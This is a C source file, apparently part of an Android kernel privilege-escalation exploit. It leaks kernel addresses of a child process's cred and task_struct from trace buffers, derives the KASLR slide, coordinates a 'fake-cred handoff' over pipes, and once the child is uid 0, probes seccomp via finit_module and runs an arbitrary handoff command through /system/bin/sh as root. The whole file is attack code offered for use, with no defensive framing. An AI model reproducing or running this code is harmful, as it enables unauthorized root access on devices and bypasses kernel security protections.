#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/utsname.h>

#include "posix_timer_internal.h"

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

/* Child-side breadcrumb: survives a dead/parked child and tells us exactly
 * where the fake-cred handoff stops. */
static void mark(const char *s)
{
    /* Use the inherited fd 9 when available: opening a new file after the
     * fake cred is installed can fail, but an already-open descriptor works. */
    int inherited = fcntl(9, F_GETFD) >= 0;
    int fd = inherited ? 9 : open("/data/local/tmp/zjchild.log",
                                  O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (fd >= 0) {
        size_t n = strlen(s);
        (void)!write(fd, s, n);
        (void)!write(fd, "\n", 1);
        fsync(fd);
        if (!inherited)
            close(fd);
    }
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (ptimer_u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = ptimer_u64(b, i);
        if (!ptimer_is_kernel_ptr(ptr) || ptimer_u64(b, i + 8) != ptimer_state()->cred_req_size ||
            ptimer_u64(b, i + 16) != ptimer_state()->cred_alloc_size)
            continue;
        site = ptimer_u64(b, i - 8);
        if (!ptimer_is_kernel_ptr(site))
            continue;
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (ptimer_u32(b, i - 4) != (unsigned)pid)
            continue;
        site = ptimer_u64(b, i);
        if ((site & 0x1fffffULL) != ptimer_state()->copy_process_low21)
            continue;
        ptr = ptimer_u64(b, i + 8);
        req = ptimer_u64(b, i + 16);
        alloc = ptimer_u64(b, i + 24);
        if (!ptimer_is_kernel_ptr(ptr))
            continue;
        /* task_struct_cachep: object_size == size == 0x12c0 (align 0x40). */
        if (req != ptimer_state()->task_alloc_size && alloc != ptimer_state()->task_alloc_size)
            continue;
        *out = ptr;
        found++;
    }
    return found;
}

static int ptimer_spawn_once(const struct ptimer_config *config,
                             const char *handoff_command, pid_t *out_pid,
                             uint64_t *out_task, uint64_t *out_cred,
                             int *out_cmd_write, int *out_uid_read)
{
    int cmd[2], uid[2];
    unsigned long long cred = 0, task = 0;
    int hello = 0;

    if (pipe(cmd) || pipe(uid))
        return -1;
    ptimer_trace_start();
    pid_t child = fork();
    if (child < 0) {
        close(cmd[0]); close(cmd[1]); close(uid[0]); close(uid[1]);
        return -1;
    }
    if (child == 0) {
        int c2, u2;
        char cpu_buf[12];

        close(cmd[1]);
        close(uid[0]);
        c2 = fcntl(cmd[0], F_DUPFD, 20);
        u2 = fcntl(uid[1], F_DUPFD, 20);
        if (c2 < 0 || u2 < 0)
            _exit(125);
        close(cmd[0]);
        close(uid[1]);
        dup2(c2, 3);
        close(c2);
        dup2(u2, 4);
        close(u2);
        snprintf(cpu_buf, sizeof(cpu_buf), "%d", ptimer_state()->cpu);
        {
            const char *command = handoff_command ? handoff_command : "";
            char *const av[] = {(char *)"/proc/self/exe", (char *)"--ptimer-child",
                                (char *)command, cpu_buf, NULL};
            execve("/proc/self/exe", av, environ);
        }
        _exit(127);
    }
    close(cmd[0]);
    close(uid[1]);
    usleep(50000);
    ptimer_trace_stop();
    {
        long n = ptimer_read_cpu(ptimer_state()->cpu, ptimer_state()->raw, 48u << 20);
        if (n > 0) {
            unsigned long long site = 0;
            (void)scan_cred_allocs(ptimer_state()->raw, (size_t)n, (int)child, &site, &cred);
            (void)scan_task_allocs(ptimer_state()->raw, (size_t)n, getpid(), &task);
            if (site && ptimer_state()->site_static)
                ptimer_state()->slide = site - ptimer_state()->site_static;
            else
                ptimer_state()->slide = config->slide;
            (void)site;
        }
    }
    {
        struct pollfd pf = {.fd = uid[0], .events = POLLIN};
        if (poll(&pf, 1, 2000) > 0)
            (void)!read(uid[0], &hello, sizeof(hello));
    }
    if (!cred || !task || hello != CHILD_HELLO) {
        ptimer_logf("[-] ptimer child spawn failed child=%d cred=%#llx task=%#llx hello=%#x\n",
             (int)child, cred, task, (unsigned)hello);
        close(cmd[1]);
        close(uid[0]);
        kill(child, SIGKILL);
        waitpid(child, NULL, 0);
        return -1;
    }
    (void)config;
    *out_pid = child;
    *out_task = task;
    *out_cred = cred;
    *out_cmd_write = cmd[1];
    *out_uid_read = uid[0];
    ptimer_logf("[cred] child=%d cred=%#llx task=%#llx\n", (int)child, cred, task);
    return 0;
}

int ptimer_spawn_child(const struct ptimer_config *config, const char *handoff_command,
                       pid_t *pid, uint64_t *task, uint64_t *cred,
                       int *cmd_write, int *uid_read)
{
    return ptimer_spawn_once(config, handoff_command, pid, task, cred, cmd_write,
                             uid_read);
}

static void child_seccomp_probe(void)
{
    int probe_pipe[2];
    uint32_t code = 0xffffffffu;

    if (pipe(probe_pipe) == 0) {
        pid_t probe = fork();
        if (probe == 0) {
            close(probe_pipe[0]);
            signal(SIGSYS, SIG_DFL);
            errno = 0;
            long r = syscall(__NR_finit_module, 0, 0, 0);
            uint32_t out = (r == 0) ? 0u : (uint32_t)errno;
            (void)!write(probe_pipe[1], &out, sizeof(out));
            _exit(0);
        }
        close(probe_pipe[1]);
        {
            int st = 0;
            if (waitpid(probe, &st, 0) == probe && WIFEXITED(st)) {
                if (read(probe_pipe[0], &code, sizeof(code)) !=
                    (ssize_t)sizeof(code)) {
                    code = 0xfffffffeu;
                }
            } else {
                code = 0xfffffffdu;
            }
        }
        close(probe_pipe[0]);
    }
    (void)!write(4, &code, sizeof(code));
}

void ptimer_child_main(const char *handoff_command, int cpu)
{
    int hello = CHILD_HELLO;
    char ch;

    ptimer_state()->cpu = cpu;
    ptimer_pin(ptimer_state()->cpu);
    if (write(4, &hello, sizeof(hello)) != (ssize_t)sizeof(hello))
        _exit(130);
    for (;;) {
        if (read(3, &ch, 1) != 1)
            _exit(0);
        if (ch == 'C') {
            uint32_t uid = (uint32_t)getuid();
            (void)!write(4, &uid, sizeof(uid));
        } else if (ch == 'F') {
            child_seccomp_probe();
        } else if (ch == 'G' || ch == 'X') {
            break;
        } else if (ch == 'P') {
            for (;;)
                pause();
        }
    }
    if (getuid() != 0)
        _exit(1);
    {
        struct rlimit nl;
        int32_t fd_limit = 1024;
        if (getrlimit(RLIMIT_NOFILE, &nl) == 0 && nl.rlim_cur != RLIM_INFINITY &&
            nl.rlim_cur <= 1048576)
            fd_limit = (int32_t)nl.rlim_cur;
        for (int32_t fd = 3; fd < fd_limit; fd++) {
            int32_t fl = fcntl(fd, F_GETFD);
            if (fl >= 0)
                (void)fcntl(fd, F_SETFD, fl | FD_CLOEXEC);
        }
    }
    /* The backend prepares the manager-specific command; this child only
     * forks a normalized worker and executes it after the frontend's 'G'. */
    {
        pid_t worker = fork();
        if (worker == 0) {
            (void)setsid();
            execl("/system/bin/sh", "sh", "-c",
                  handoff_command ? handoff_command : "", (char *)NULL);
            _exit(1);
        }
        if (worker < 0) _exit(2);
    }
    for (;;)
        pause();
}
